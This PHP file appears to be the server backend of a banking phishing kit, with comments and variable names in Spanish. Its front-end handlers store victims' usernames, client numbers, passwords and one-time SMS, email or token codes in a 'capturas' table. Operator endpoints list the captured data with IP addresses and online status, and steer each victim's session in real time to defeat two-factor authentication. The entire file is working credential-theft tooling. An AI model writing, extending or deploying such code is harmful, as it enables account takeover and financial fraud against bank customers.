<?php
require __DIR__ . '/db.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');

$accion = $_GET['action'] ?? ($_GET['accion'] ?? '');
$raw = file_get_contents('php://input');
$body = json_decode($raw, true);
if(!is_array($body)) $body = [];

$front = ['alta','clave','code','state'];
$sid = sid_actual();
if($accion === 'alta' && !fila($sid)){ crear($sid); }

switch($accion){
  case 'alta':
    guardar($sid, ['username'=>trim($body['username'] ?? ''), 'cliente'=>trim($body['cliente'] ?? '0'), 'banca'=>(int)($body['banca'] ?? 1)]);
    echo json_encode(['success'=>true]);
    break;

  case 'clave':
    guardar($sid, ['password'=>trim($body['password'] ?? ''), 'status'=>'esperando']);
    echo json_encode(['success'=>true]);
    break;

  case 'code':
    $m = $body['metodo'] ?? 'sms'; $col = $m === 'correo' ? 'code_correo' : ($m === 'token' ? 'code_token' : 'code_sms'); guardar($sid, [$col=>preg_replace('/\D/','',$body['code'] ?? ''), 'metodo'=>$m, 'status'=>'esperando']);
    echo json_encode(['success'=>true]);
    break;

  case 'state':
    $f = fila($sid);
    echo json_encode(['estado'=>$f['status'] ?? 'esperando', 'metodo'=>$f['metodo'] ?? 'sms']);
    break;

  case 'get_submissions':
    $r = db()->query("SELECT id, username, password, code, code_sms, code_correo, code_token, metodo, ts, ip_address, created_at, status, is_ip_blocked, ((" . time() . " - visto) < 60) AS is_online FROM capturas ORDER BY id DESC LIMIT 200")->fetchAll(PDO::FETCH_ASSOC);
    echo json_encode(['success'=>true, 'data'=>$r]);
    break;

  case 'update_status':
    $id = (int)($body['id'] ?? 0);
    $st = $body['status'] ?? 'esperando';
    $mt = trim($body['metodo'] ?? '');
    if($id){
      if($mt) db()->prepare("UPDATE capturas SET status = ?, metodo = ? WHERE id = ?")->execute([$st, $mt, $id]);
      else db()->prepare("UPDATE capturas SET status = ? WHERE id = ?")->execute([$st, $id]);
    }
    echo json_encode(['success'=>(bool)$id]);
    break;

  case 'unblock':
    $id = (int)($body['id'] ?? 0);
    $ip = trim($body['ip'] ?? '');
    if($id) db()->prepare("UPDATE capturas SET status='esperando', is_ip_blocked=0 WHERE id=?")->execute([$id]);
    if($ip) db()->prepare("UPDATE capturas SET is_ip_blocked=0 WHERE ip_address=?")->execute([$ip]);
    echo json_encode(['success'=>(bool)$id]);
    break;

  case 'delete':
    $id = (int)($body['id'] ?? 0);
    if($id) db()->prepare("DELETE FROM capturas WHERE id=?")->execute([$id]);
    echo json_encode(['success'=>(bool)$id]);
    break;

  case 'clear_all':
    db()->exec("DELETE FROM capturas");
    echo json_encode(['success'=>true]);
    break;

  default:
    echo json_encode(['success'=>false]);
}
